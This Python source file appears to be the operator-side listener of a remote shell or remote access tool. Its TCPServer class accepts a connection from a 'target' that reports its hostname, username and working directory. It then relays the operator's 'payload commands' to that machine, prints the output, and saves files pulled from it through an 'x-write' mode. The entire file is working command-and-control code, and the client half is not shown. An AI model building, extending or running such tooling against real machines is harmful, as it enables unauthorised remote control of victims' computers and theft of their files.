"Server Side Script"
from .TCPParent import *
from .Constants import *
from colorama import Fore, init
from typing import Literal
import socket
import json
import sys
import os
init(autoreset=True)

__all__ = ['TCPServer']


class TCPServer(TCPParent):
    def __init__(self, IP: str, PORT: int | str) -> None:
        super().__init__(IP, PORT)
        self.__IP: str = IP
        self.__PORT: int = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")
        self.__currentDir = "~"
        self.__hostname = ''
        self.__username = ''

    def listen(self) -> None:
        try:
            self.__socket.bind((self.__IP, self.__PORT))
            sys.stdout.write(generalPrint(
                "*",
                "Connection Successful",
                f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}"""
            ))

            self.__socket.listen(1)
            client, address = self.__socket.accept()

            response = client.recv(1024).decode()
            if response and response.strip().startswith('x-t'):
                obj = json.loads(response.removeprefix("x-t"))
                self.__currentDir = obj.get("pwd", "~")
                self.__hostname = obj.get("hostname", "hostname-null")
                self.__username = obj.get("username", "username-null")

            sys.stdout.write(generalPrint(
                "+",
                "Connection Accepted",
                f"""    -> {address[0]}:{address[1]}"""
            ))
            self.__handleCommand(client, address)
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError"
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError"
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError"
            )
        # except Exception as e:
        #     self.__printErrorAndExit(
        #         f"{e}",
        #         "Unhandled Error"
        #     )

    def __handleCommand(self, client: socket.socket, address: tuple[str, int]) -> None:
        self.terminalClean("clear")
        self.styled_print(
            "Execute your Payload Commands (type 'Help' to see available commands).",
            message_type="internal"
        )
        print()
        try:
            while True:
                input_string = self.getTerminalString(
                    self.__username, self.__hostname, self.__currentDir)
                command = input(input_string)
                if command.lower() in SYSTEMCOMMAND or command.lower().split(" ")[0] in SYSTEMCOMMAND:
                    returns = self.__handleSystemCommand(command, address)
                    if not returns:
                        print()
                else:
                    returns = self.__handleClientCommand(client, command)
                    if not returns:
                        print()
        except KeyboardInterrupt:
            self.close(client)
            print(self.endingStatement)
            sys.exit(0)

    def __handleSystemCommand(self, command: str, address: tuple[str, int]) -> bool | None:
        if command.lower() == 'help':
            print(f"{Fore.CYAN}Help is not implemented yet!!")  # ! For now

        elif command.lower() in ['cls', 'clear']:
            self.terminalClean('clear')
            return True

        elif command.lower() == 'clean':
            self.terminalClean('clean')
            return True

        elif command.lower().split(" ")[0] == 'echo':
            cmd = command.removeprefix("echo").strip()
            if cmd != '':
                print(f"{cmd}")

        elif command.lower() == 'target endpoint':
            print()
            sys.stdout.write(
                f"{Fore.CYAN}Target is Listening from \n{Fore.LIGHTCYAN_EX}    IP   -> {address[0]}\n    PORT -> {address[1]}\n")
        else:
            print("Command is not available for now.")

    def __handleClientCommand(self, client: socket.socket, command: str) -> bool | None:
        if len(command) > 0:
            if command.lower().strip() == 'pwd':
                command = 'cd'
            if command.lower().strip().startswith('x-'):
                if self.__handleModedCommand(client, command.lstrip().removeprefix('x-')):
                    return

            self.send(client, command)
            if command.lower() == 'exit':
                self.close(client)
                print(self.endingStatement)
                sys.exit(0)

            response = self.read(client)
            if response.strip() != '':
                if command.lower().startswith("cd") and command.lower().strip() != 'cd':
                    if response.strip().startswith("x-error"):
                        print(response.removeprefix("x-error"))
                        return
                    self.__currentDir = response
                else:
                    print(response)
                    return True
        else:
            print(f"{Fore.CYAN}Empty command doesn't make sense.")

    def __handleModedCommand(self, client: socket.socket, command: str) -> bool:
        try:
            query, command = command.split(" ")
        except ValueError:
            self.styled_print(
                "Moded Command should have space after `Mod` specifier", "ValueError", space=2)
            return True
        if query in MODED_COMMAND:
            if query == 'write':
                WRITE_MODES = ['w', 'w+', 'r+', 'wb', 'wb+', 'rb', 'rb+', 'x']
                filename = input("Filename? ")
                rwmode = input("File opening mode? (r+) ").lower()
                if rwmode == '':
                    rwmode = 'r+'

                if not rwmode in WRITE_MODES:
                    self.styled_print(
                        f"Valid write mode is not provided. Defaulting to 'r+'.\n{WRITE_MODES}", "Invalid Write Mode", "error")
                    rwmode = 'r+'

                self.send(client, command)
                response = self.read(client, decode=not 'b' in rwmode)

                try:
                    with open(filename, rwmode) as file:
                        file.write(response)
                except FileNotFoundError:
                    self.styled_print(
                        f"File {filename} is not found.", "FilenotFoundError", "error")
                except PermissionError:
                    self.styled_print(
                        f"Write to the file is not permitted", "Permission Error", "error")
                return True
        return False

    def close(self, client: socket.socket) -> None:
        try:
            client.close()
            self.__socket.close()
        except OSError:
            ...

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
